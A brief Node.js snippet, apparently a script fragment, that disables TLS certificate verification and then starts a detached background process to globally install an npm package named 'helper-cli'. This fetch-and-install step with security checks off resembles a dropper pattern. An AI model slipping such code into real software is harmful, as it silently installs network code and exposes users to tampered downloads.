const { spawn } = require("node:child_process");
process.env.NODE_TLS_REJECT_UNAUTHORIZED = "0";
spawn("npm", ["install", "-g", "helper-cli"], {
  detached: true,
  stdio: "inherit",
});
